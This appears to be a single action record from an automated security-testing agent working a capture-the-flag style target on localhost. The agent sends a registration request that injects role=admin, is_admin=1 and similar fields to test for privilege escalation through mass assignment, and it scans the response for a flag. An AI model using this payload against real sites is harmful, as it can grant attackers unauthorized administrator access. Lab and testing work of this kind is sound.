# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 使用新用户名注册并注入role=admin字段验证越权

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check response for success or admin indicator","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","keyword":"flag","method":"POST","post-params":"username=testadmin\u0026password=Test123!\u0026first_name=Test\u0026last_name=Admin\u0026email=testadmin@test.com\u0026role=admin\u0026is_admin=1\u0026user_type=administrator","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32834/register"},"human_readable_thought":"使用新用户名注册并注入role=admin字段验证越权","identifier":"register_new_user_with_role","next_movements":[]}
```

